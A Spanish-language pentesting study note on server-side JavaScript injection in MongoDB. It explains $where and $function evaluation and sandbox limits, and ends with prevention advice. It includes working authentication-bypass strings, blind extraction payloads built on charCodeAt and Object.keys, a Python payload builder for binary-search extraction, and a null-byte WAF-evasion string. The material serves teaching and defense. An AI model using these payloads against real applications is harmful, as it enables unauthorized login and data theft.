---
tags:
  - Web/Red-Team
  - NoSQLi
  - Pentesting/Explotacion
Descripción: "Inyección de JavaScript server-side vía $where, $function, $accumulator y mapReduce: qué hay dentro del sandbox de SpiderMonkey y por qué no es RCE"
Fecha de actualización: 2026-12-17
Nota previa: "[[06 - Inyección en el aggregation pipeline]]"
Nota siguiente: "[[08 - NoSQLi en Mongoose y el stack Node]]"
Area: "[[NoSQL Injection.base|NoSQL Injection]]"
---

La **Server-Side JavaScript Injection (SSJI)** es el tercer sink y el único exclusivo de MongoDB: <mark style="background: #ADCCFFA6;">el servidor evalúa JavaScript controlado por el atacante</mark>. A diferencia de la inyección de operadores, aquí sí es inyección de **sintaxis** — se rompe una cadena, como en la SQLi clásica — y por eso el *casting* de tipo no protege.

# Los cuatro puntos donde MongoDB ejecuta JavaScript

| Operador | Dónde vive | Contexto del documento |
| - | - | - |
| `$where` | Filtro de `find()`/`update()` | `this` o `obj` = el documento actual |
| `$function` | Etapa de agregación / dentro de `$expr` | Argumentos declarados en `args` |
| `$accumulator` | Etapa `$group` del pipeline | Acumula sobre el grupo |
| `mapReduce` | Comando propio (legacy) | `this` en `map`, array en `reduce` |

<mark style="background: #FFB8EBA6;">Casi todo el material solo menciona `$where`</mark>, pero si has llegado al [[06 - Inyección en el aggregation pipeline|pipeline]], `$function` es el camino a JavaScript sin necesidad de que exista un `$where` concatenado — y con argumentos arbitrarios, lo que lo hace más cómodo:

```json
[ { "$addFields": { "x": { "$function": {
      "body": "function(){ return 1+1 }",
      "args": [], "lang": "js" } } } } ]
```

# El mecanismo de `$where`

`$where` recibe una expresión JavaScript que MongoDB evalúa **por cada documento** de la colección. Si la entrada del usuario se concatena en esa cadena, hay inyección de código:

```javascript
db.users.find({ $where: 'this.username == "' + req.body['username'] +
                        '" && this.password == "' + req.body['password'] + '"' });
```

El valor de `username` entra dentro de unas comillas dobles. Cerrarlas y añadir lógica propia es todo el ataque.

# Bypass de autenticación

Se inyecta en `username` una expresión que hace verdadera la condición completa:

```javascript
username = '" || true || "'
// → this.username == "" || true || "" && this.password == "..."
```

<mark style="background: #ADCCFFA6;">Es JavaScript puro: `|| true ||` cortocircuita y toda la expresión vale `true`</mark>, así que el filtro casa el primer documento y autenticamos. Variantes equivalentes, por si alguna comilla o carácter está filtrado:

```text
" || 1==1 || "
" || "a"=="a
' || 'a'=='a
" || this.username.match(/.*/) || "
"; return true; var x="
" || true; //
```

<mark style="background: #FFB86CA6;">El truco del comentario `//` es el más robusto</mark>: corta lo que el backend añada detrás, sin necesidad de equilibrar comillas. Y a diferencia de la inyección de operadores, aquí puedes **verificar el payload en la consola del navegador** antes de enviarlo: pega la expresión completa con un documento de ejemplo y comprueba que evalúa a `true`.

# Extracción ciega con los métodos de string

Como se ejecuta JavaScript real, dispones de todos los métodos de `String`. `this.username.match()` reproduce el `$regex` anclado de la [[05 - Extracción de datos ciega y automatización|extracción ciega]]:

```javascript
" || (this.username.match('^.*'))  || "    // control positivo
" || (this.username.match('^H.*')) || "    // ¿empieza por H? → sí
" || (this.username.match('^HT.*'))|| "    // → sí
```

Y hay métodos que el `$regex` no te da:

```javascript
" || this.password.length == 12 || "              // longitud exacta, 1 petición
" || this.password.charCodeAt(0) > 64 || "        // comparación numérica → binaria
" || this.password.startsWith('adm') || "         // más legible que match
" || Object.keys(this).length == 7 || "           // ¿cuántos campos tiene el documento?
" || Object.keys(this)[3] == 'resetToken' || "    // ¡enumerar los NOMBRES de los campos!
```

> [!success]+ `Object.keys(this)` es la primitiva que `$regex` no tiene
> <mark style="background: #FF5582A6;">Con `$regex` solo puedes preguntar por campos cuyo nombre ya conoces; con `$where` puedes **enumerar el esquema**</mark>. `Object.keys(this).length` da el número de campos y `Object.keys(this)[i]` permite extraer cada nombre carácter a carácter con el mismo oráculo. En una colección sin esquema declarado, descubrir que existe un campo `apiKey` o `internalNotes` vale más que volcar los que ya veías.

# Búsqueda binaria con `charCodeAt()`

El equivalente en SSJI de la [[05 - Extracción de datos ciega y automatización#La optimización que importa: búsqueda binaria con clases de carácter|búsqueda binaria]]: comparar el código ASCII del carácter contra un punto medio.

```javascript
" || (this.username.startsWith('HTB{') && this.username.charCodeAt(4) > 80) || "
```

<mark style="background: #FFB86CA6;">Sobre el charset imprimible (32-127), la extracción de un nombre de usuario baja de ~1.678 peticiones (2 min 40 s) a 286 (24 s)</mark> — la misma mejora O(log₂N), con la ventaja de que aquí no hay que escapar metacaracteres de regex, porque no hay regex.

El esqueleto del script es el de la nota anterior, cambiando solo el payload:

```python
def payload(index: int, mid: int) -> str:
    return (f'" || (this.username.length > {index} && '
            f'this.username.charCodeAt({index}) > {mid}) || "')

# en oracle(): data = {"username": payload(i, mid), "password": "x"}
```

La comprobación `length > index` evita el falso negativo de leer más allá del final de la cadena, donde `charCodeAt()` devuelve `NaN` y toda comparación da `false` — lo que un script ingenuo interpreta como "el carácter es menor que el punto medio" y hace divergir la búsqueda.

# Qué hay realmente dentro del sandbox

El error más extendido es esperar RCE de un `$where`. No la hay, y conviene saber por qué para no perder el tiempo.

MongoDB evalúa el JavaScript con **SpiderMonkey** (el motor de Firefox; sustituyó a V8 en la versión 3.2) dentro de un *scope* restringido:

| Disponible | No disponible |
| - | - |
| `this` / `obj` — el documento actual | `require()`, `process`, `fs`, `child_process` |
| `String`, `Array`, `Object`, `Math`, `JSON`, `Date`, `RegExp` | `db` y cualquier acceso a otras colecciones (en versiones modernas) |
| `parseInt`, `isNaN`, operadores, control de flujo | `sleep()`, cualquier primitiva de espera |
| `print()`, `tojson()` (sin canal de salida útil) | Red, sistema de ficheros, variables de entorno |

<mark style="background: #8000E1A6;">El techo real es: bypass de lógica, extracción de datos y enumeración del esquema — no ejecución de comandos</mark>. Hay un matiz importante: el objeto `db` **sí** estaba accesible en versiones muy antiguas, lo que permitía consultar otras colecciones desde `$where`. En MongoDB moderno no, y la vía para cruzar colecciones es el [[06 - Inyección en el aggregation pipeline|pipeline]].

> [!warning]+ Estado de la SSJI en 2026: en retirada, no muerta
> Tres factores limitan su alcance hoy:
> - <mark style="background: #FF5582A6;">**MongoDB Atlas deshabilita el JavaScript server-side**</mark>. Como Atlas es el despliegue mayoritario, la SSJI está descartada de entrada en buena parte de los objetivos.
> - En self-hosted, `security.javascriptEnabled: false` la apaga, y es una recomendación de *hardening* habitual.
> - Desde **MongoDB 8.0**, `$where`, `$function` y `$accumulator` están **deprecados** y el servidor registra un warning al usarlos ([docs 8.0](https://www.mongodb.com/docs/v8.0/reference/operator/query/where/)).
>
> Sigue vivo en despliegues self-hosted con código heredado, en versiones anteriores a la 8, y —sobre todo— en [[08 - NoSQLi en Mongoose y el stack Node|Mongoose]], donde CVE-2024-53900 y CVE-2025-23061 inyectaban `$where` desde el cliente **aunque la aplicación nunca lo usara**.

# El null byte: qué hace y qué no

Un payload que circula mucho:

```text
' && this.password.match(/.*/)//+%00
```

Conviene entender cada pieza, porque la mitad es mito:

- <mark style="background: #ADCCFFA6;">El `//` comenta lo que el backend concatene después</mark>. Esta es la parte que de verdad funciona y la que hay que conservar.
- El `%00` **no** trunca el JavaScript que evalúa MongoDB: las cadenas de SpiderMonkey no son *null-terminated*, así que el motor lo trata como un carácter más. Su único uso real es **evadir un WAF o sanitizador escrito en C** que trate el `\0` como fin de cadena y deje de inspeccionar a partir de ahí. Es una técnica de [[14 - Evasión de filtros y WAF en NoSQL|evasión]], no de inyección.
- El `+` es un espacio URL-encoded; en un cuerpo `x-www-form-urlencoded` separa el `//` del `%00`.

# Prevención

El *casting* de tipo no sirve aquí, porque no se inyecta un objeto sino texto. La corrección es **eliminar la evaluación de JavaScript**:

```php
// Vulnerable: $where con JS concatenado
$q = ['$where' => 'this.username === "' . $_POST['username'] . '"'];

// Corregido: operadores normales
$q = ['username' => strval($_POST['username'])];
```

Si la lógica necesitaba comparar dos campos del mismo documento, el reemplazo oficial es `$expr` con operadores de agregación, que no evalúa JavaScript:

```javascript
db.products.find({ $expr: { $lt: ["$price", "$cost"] } })
```

> [!info]+ El matiz de rendimiento de `$expr` que no hay que vender de más
> `$expr` **solo** aprovecha índices cuando compara un campo contra una **constante**. Comparar dos campos del mismo documento hace `COLLSCAN` igual que `$where`. <mark style="background: #FFB8EBA6;">La ventaja real de migrar a `$expr` es eliminar el motor JavaScript, no ganar un índice</mark>. Y, además de reescribir, conviene deshabilitar la evaluación de JS en el servidor si el proyecto no la necesita.

> [!info]+ Relación con otras inyecciones de código
> La SSJI es a MongoDB lo que la [[00 - Motores de plantillas e introducción a SSTI|SSTI]] es a los motores de plantillas: entrada del usuario evaluada como código en el servidor. La diferencia es el sandbox — la SSTI escala a RCE porque el contexto de la plantilla suele exponer objetos del lenguaje anfitrión; el de `$where` no expone nada.

El caso donde la SSJI aparece hoy de verdad, y sin que la aplicación use `$where`: [[08 - NoSQLi en Mongoose y el stack Node]].

> [!info]+ Fuentes
> - MongoDB Manual: [`$where`](https://www.mongodb.com/docs/manual/reference/operator/query/where/) · [`$function`](https://www.mongodb.com/docs/manual/reference/operator/aggregation/function/) · [`$accumulator`](https://www.mongodb.com/docs/manual/reference/operator/aggregation/accumulator/) · [`$expr`](https://www.mongodb.com/docs/manual/reference/operator/query/expr/)
> - [MongoDB — Server-side JavaScript y `security.javascriptEnabled`](https://www.mongodb.com/docs/manual/core/server-side-javascript/)
> - [PortSwigger — Exploiting syntax injection to extract data](https://portswigger.net/web-security/nosql-injection#exploiting-syntax-injection-to-extract-data)
